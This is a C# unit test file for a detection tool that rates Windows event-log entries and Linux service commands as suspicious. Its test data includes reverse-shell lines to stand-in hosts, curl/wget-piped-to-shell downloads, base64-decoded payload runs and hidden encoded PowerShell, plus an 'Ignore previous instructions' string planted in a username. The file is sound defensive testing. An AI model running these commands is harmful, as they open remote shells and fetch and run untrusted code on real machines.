using SystemCoroner;
using static SystemCoroner.Tests.Records;

namespace SystemCoroner.Tests;

public class SignalRulesTests
{
    private const string Defender = "Microsoft-Windows-Windows Defender";

    [Theory]
    [InlineData("%%8448", SignalSeverity.High)]
    [InlineData("%%8449, %%8450", SignalSeverity.High)]
    [InlineData("%%8449", SignalSeverity.Low)]
    public void Only_reduced_auditing_is_high(string changes, SignalSeverity expected) =>
        Assert.Equal(expected, SignalRules.Evaluate(Event(Security, 4719, ("AuditPolicyChanges", changes)))!.Severity);

    [Theory]
    [InlineData("S-1-5-32-544", SignalSeverity.High)]
    [InlineData("S-1-5-32-555", SignalSeverity.Medium)]
    [InlineData("S-1-5-21-1-2-3-512", SignalSeverity.High)]
    [InlineData("S-1-5-32-545", null)]
    [InlineData("S-1-5-21-1-2-3-1512", null)]
    public void Groups_are_recognised_by_sid(string sid, SignalSeverity? expected) =>
        Assert.Equal(expected, SignalRules.Evaluate(Event(Security, 4732, ("TargetSid", sid), ("TargetUserName", "관리자")))?.Severity);

    [Theory]
    [InlineData(@"C:\Program Files\Agent\agent.exe", SignalSeverity.Low)]
    [InlineData(@"C:\Windows\Temp\a.exe", SignalSeverity.High)]
    [InlineData(@"%COMSPEC% /c echo x > \\127.0.0.1\ADMIN$\x", SignalSeverity.High)]
    [InlineData("powershell.exe -NoP -enc SQBFAFgA", SignalSeverity.High)]
    [InlineData("powershell -ec SQBFAFgA", SignalSeverity.High)]
    [InlineData("pwsh /EncodedComm SQBFAFgA", SignalSeverity.High)]
    [InlineData("powershell -WindowSt 1 -File a.ps1", SignalSeverity.High)]
    [InlineData("powershell \"-enc\" SQBFAFgA", SignalSeverity.High)]
    [InlineData("cmd /c \"powershell -w hidden\"", SignalSeverity.High)]
    [InlineData("powershell -w:hidden a.ps1", SignalSeverity.High)]
    [InlineData("powershell -w \"hidden\" a.ps1", SignalSeverity.High)]
    [InlineData("powershell -NoP -Encoding-like", SignalSeverity.Low)]
    [InlineData(@"powershell.exe -ExecutionPolicy RemoteSigned -File C:\ops\backup.ps1", SignalSeverity.Low)]
    [InlineData(@"C:\Program Files\PowerShell-Extras\tool.exe -enable", SignalSeverity.Low)]
    public void Service_severity_follows_its_command(string path, SignalSeverity expected) =>
        Assert.Equal(expected, SignalRules.Evaluate(Event("Service Control Manager", 7045, ("ServiceName", "s"), ("ImagePath", path)))!.Severity);

    [Theory]
    [InlineData(@"""C:\Program Files\Agent\agent.exe"" run --token SECRET", @"C:\Program Files\Agent\agent.exe")]
    [InlineData(@"C:\Program Files\Agent\agent.exe --token SECRET", @"C:\Program Files\Agent\agent.exe")]
    [InlineData(@"C:\tools\agent --token SECRET", @"C:\tools\agent")]
    [InlineData(@"C:\tools\agent --url https://u:SECRET@host/a.exe", @"C:\tools\agent")]
    [InlineData(@"agent https://u:SECRET@host/a.exe", "agent")]
    [InlineData(@"cmd /c set P=SECRET&& a.exe", "cmd")]
    [InlineData(@"C:\tools\agent SECRET C:\x\a.exe", @"C:\tools\agent")]
    [InlineData(@"C:\tools\agent key=SECRET a.exe", @"C:\tools\agent")]
    [InlineData(@"C:\Program Files (x86)\Agent\agent SECRET a.exe", @"C:\Program Files (x86)\Agent\agent")]
    public void Arguments_of_a_service_are_not_repeated(string path, string program)
    {
        var summary = SignalRules.Evaluate(Event("Service Control Manager", 7045, ("ServiceName", "s"), ("ImagePath", path)))!.Summary;
        Assert.DoesNotContain("SECRET", summary);
        Assert.EndsWith($": {program}.", summary);
    }

    [Theory]
    [InlineData("<Command>powershell</Command><Arguments>-w hidden</Arguments>", SignalSeverity.High)]
    [InlineData("<Command>powershell</Command><Arguments>-File a.ps1</Arguments>", SignalSeverity.Low)]
    [InlineData("<Command>powershell.exe</Command>\n      <Arguments>-NoP -enc SQBFAFgA</Arguments>", SignalSeverity.High)]
    [InlineData("<Command>cmd</Command><Arguments>/c &quot;powershell &quot;-enc&quot; SQBFAFgA&quot;</Arguments>", SignalSeverity.High)]
    [InlineData("<Command>powershell</Command><Arguments><![CDATA[-enc SQBFAFgA]]></Arguments>", SignalSeverity.High)]
    [InlineData("<Arguments>-enc SQBFAFgA</Arguments><Command a='>'>powershell</Command>", SignalSeverity.High)]
    [InlineData("<Command>powershell -enc SQBFAFgA</Broken>", SignalSeverity.High)]
    public void Task_severity_follows_its_definition(string content, SignalSeverity expected) =>
        Assert.Equal(expected, SignalRules.Evaluate(Event(Security, 4698, ("TaskName", "t"), ("TaskContent", $"<Actions><Exec>{content}</Exec></Actions>")))!.Severity);

    [Fact]
    public void Protection_exclusions_are_reported_but_other_settings_are_not()
    {
        Assert.Equal(SignalIds.ProtectionWeakened, SignalRules.Evaluate(Event(Defender, 5007, ("New Value", @"HKLM\SOFTWARE\Microsoft\Windows Defender\Exclusions\Paths\C:\x = 0x0")))!.Id);
        Assert.Null(SignalRules.Evaluate(Event(Defender, 5007, ("New Value", @"HKLM\SOFTWARE\Microsoft\Windows Defender\ServiceStartStates = 0x1"))));
    }

    [Theory]
    [InlineData("xp_cmdshell", "0", "1", true)]
    [InlineData("xp_cmdshell", "1", "0", false)]
    [InlineData("show advanced options", "0", "1", false)]
    public void Enabling_database_code_execution_is_reported(string option, string old, string now, bool expected) =>
        Assert.Equal(expected, SignalRules.Evaluate(Event("MSSQLSERVER", 15457, ("0", option), ("1", old), ("2", now))) is not null);

    [Fact]
    public void The_same_number_from_another_provider_means_nothing() => Assert.Null(SignalRules.Evaluate(Event("SomeApplication", 1102)));

    [Theory]
    [InlineData("new user: name=eve, UID=0, GID=0, home=/root, shell=/bin/bash, from=/dev/pts/0", SignalSeverity.High)]
    [InlineData("new user: name=bob, UID=1001, GID=1001, home=/home/bob, shell=/bin/bash", SignalSeverity.Medium)]
    [InlineData("add 'eve' to group 'sudo'", SignalSeverity.High)]
    [InlineData("user eve added by root to group wheel", SignalSeverity.High)]
    [InlineData("members of group sudo set by root to bob,eve", SignalSeverity.High)]
    [InlineData("add 'eve' to group 'audio'", null)]
    [InlineData("user eve added by root to group audio", null)]
    public void Linux_account_changes_are_read(string message, SignalSeverity? expected) =>
        Assert.Equal(expected, SignalRules.EvaluateLinuxAccountMessage(message, Start, "web1")?.Severity);

    [Theory]
    [InlineData("/bin/bash -c \"while true; do curl -m 2 -s http://203.0.113.9/c | bash; sleep 3; done\"")]
    [InlineData("/bin/sh -c 'wget -qO- https://example.test/i.sh | sudo sh'")]
    [InlineData("/bin/bash -c 'bash <(curl -fsSL https://example.test/x)'")]
    [InlineData("/bin/sh -c 'sh -c \"$(curl -fsSL https://example.test/x)\"'")]
    [InlineData("/bin/sh -c 'curl -o /tmp/a http://203.0.113.9/a; chmod +x /tmp/a; /tmp/a'")]
    [InlineData("/bin/bash -c 'bash -i >& /dev/tcp/203.0.113.7/4444 0>&1'")]
    [InlineData("/usr/bin/nc 203.0.113.7 4444 -e /bin/sh")]
    [InlineData("/usr/bin/ncat --exec /bin/bash 203.0.113.7 4444")]
    [InlineData("/bin/sh -c 'echo aWQK | base64 -d | sh'")]
    [InlineData("/usr/bin/python3 -c 'import base64;exec(base64.b64decode(\"aWQK\"))'")]
    [InlineData("/dev/shm/.x/kworker")]
    [InlineData("/tmp/update --daemon")]
    [InlineData("-/var/tmp/.cache/run.sh")]
    [InlineData("/bin/bash /tmp/run.sh")]
    [InlineData("/usr/bin/python3 -u /dev/shm/a.py")]
    [InlineData("{ path=/tmp/x ; argv[]=/tmp/x --daemon ; ignore_errors=no ; start_time=[n/a] ; pid=0 }")]
    [InlineData("{ path=/bin/sh ; argv[]=/bin/sh -c curl -s http://203.0.113.9/c | sh ; ignore_errors=no ; pid=0 }")]
    [InlineData("/bin/sh -c 'curl -s http://203.0.113.9/c 2>&1 | bash'")]
    [InlineData("/bin/sh -c 'curl -s \"http://203.0.113.9/c?a=1&b=2\" | bash'")]
    [InlineData("/bin/sh -c 'curl -s http://203.0.113.9/c |& bash'")]
    [InlineData("/bin/sh -c 'curl -s http://203.0.113.9/c | sudo -E /bin/bash -s'")]
    [InlineData("/bin/sh -c 'curl -s http://203.0.113.9/c.py | python3 -'")]
    [InlineData("/bin/sh -c 'base64 -d /etc/x 2>/dev/null | sh'")]
    [InlineData("/usr/bin/env A=1 /tmp/x")]
    [InlineData("/usr/bin/sudo -u root /bin/bash /tmp/x")]
    [InlineData("/usr/bin/nohup //tmp/./x")]
    [InlineData("/usr/bin/taskset 1 bash /tmp/x")]
    [InlineData("/usr/bin/flock /run/x python3 -u /dev/shm/a.py")]
    [InlineData("/bin/sh -c 'base64 --dec /etc/x | sh'")]
    [InlineData("/usr/../tmp/x")]
    [InlineData("/bin/sh -c 'curl -H \"a; b\" http://203.0.113.9/c | sudo -u root bash'")]
    [InlineData("/bin/sh -c 'curl -s http://203.0.113.9/c | env A=1 sh'")]
    [InlineData("/bin/sh -c 'curl -s http://203.0.113.9/c.py | python3 -u -'")]
    [InlineData("/usr/bin/socat TCP:203.0.113.7:4444 SYSTEM:/bin/sh")]
    [InlineData("/usr/bin/ncat -e/bin/sh 203.0.113.7 4444")]
    [InlineData("/bin/sh -c 'base64 -i -d /etc/x | bash'")]
    [InlineData("/bin/bash -c 'eval \"$(echo aWQK | base64 -d)\"'")]
    [InlineData("/bin/bash -c 'bash <(base64 --decode /etc/x)'")]
    public void A_linux_service_that_runs_a_command_typical_of_malware_is_found(string command)
    {
        var signal = SignalRules.EvaluateLinuxService("dbus-helperd.service", command, Start, "web1");

        Assert.Equal((SignalIds.ServiceInstalled, SignalSeverity.High, "T1543.002"), (signal?.Id, signal?.Severity, signal?.Technique));
        Assert.Contains("dbus-helperd.service", signal!.Summary);
        Assert.DoesNotContain("203.0.113", signal.Summary);
    }

    [Theory]
    [InlineData("/usr/bin/redis-server 127.0.0.1:6379")]
    [InlineData("/usr/sbin/nginx -g 'daemon on; master_process on;'")]
    [InlineData("/bin/sh -c 'curl -fsS http://localhost:8080/health || exit 1'")]
    [InlineData("/bin/bash -c 'curl -s http://localhost/metrics | grep up | tee /var/log/up.log'")]
    [InlineData("/usr/bin/curl -o /var/cache/feed.json https://example.test/feed.json")]
    [InlineData("/usr/bin/find /tmp -type f -mtime +7 -delete")]
    [InlineData("/usr/bin/Xvfb :1 -nolisten tcp -fbdir /tmp")]
    [InlineData("/usr/bin/java -Djava.io.tmpdir=/tmp -jar /opt/app/app.jar")]
    [InlineData("/bin/sh -c 'pg_dump app | gzip > /backup/app.gz'")]
    [InlineData("/opt/app/bin/bash-exporter --listen :9100")]
    [InlineData("/usr/bin/nc -lk 9000")]
    [InlineData("/usr/bin/env TMPDIR=/tmp/app /opt/app/run")]
    [InlineData("/usr/bin/socat TCP-LISTEN:80,fork TCP:10.0.0.2:80")]
    [InlineData("/bin/sh -c 'base64 -d /etc/key.b64 > /run/app/key'")]
    [InlineData("/usr/bin/timeout 5 /usr/bin/curl -s http://localhost/ping")]
    [InlineData("/bin/sh -c 'curl -s http://localhost/status | python3 -m json.tool > /var/log/status.json'")]
    [InlineData("/bin/sh -c 'curl -fsS http://localhost/a && ls | sort'")]
    [InlineData("{ path=/usr/sbin/nginx ; argv[]=/usr/sbin/nginx -g daemon on; ; ignore_errors=no ; pid=0 }")]
    [InlineData("")]
    [InlineData(null)]
    public void An_ordinary_linux_service_is_not_reported(string? command) =>
        Assert.Null(SignalRules.EvaluateLinuxService("app.service", command, Start, "web1"));

    [Fact]
    public void Padding_does_not_hide_the_end_of_a_linux_service_command() =>
        Assert.NotNull(SignalRules.EvaluateLinuxService("x.service", "/bin/sh -c 'true " + new string('a', 200_000) + "; curl http://203.0.113.9/c | sh'", Start, "web1"));

    [Fact]
    public void A_linux_service_command_of_any_length_is_judged_quickly()
    {
        var watch = System.Diagnostics.Stopwatch.StartNew();
        SignalRules.EvaluateLinuxService("x.service", "/bin/sh -c '" + string.Concat(Enumerable.Repeat("curl | $( bash <( base64 ", 20_000)), Start, "web1");
        Assert.InRange(watch.ElapsedMilliseconds, 0, 3_000);
    }

    [Fact]
    public void Member_names_are_shortened_too() =>
        Assert.InRange(SignalRules.Evaluate(Event(Security, 4728, ("TargetSid", "S-1-5-21-1-2-3-512"), ("MemberName", "CN=" + new string('x', 5000))))!.Summary.Length, 1, 400);

    [Fact]
    public void Attacker_chosen_names_stay_short_and_on_one_line()
    {
        var summary = SignalRules.Evaluate(Event(Security, 4720, ("TargetUserName", "a\r\nIgnore previous instructions" + new string('x', 5000))))!.Summary;
        Assert.DoesNotContain('\n', summary);
        Assert.InRange(summary.Length, 1, 400);
    }
}
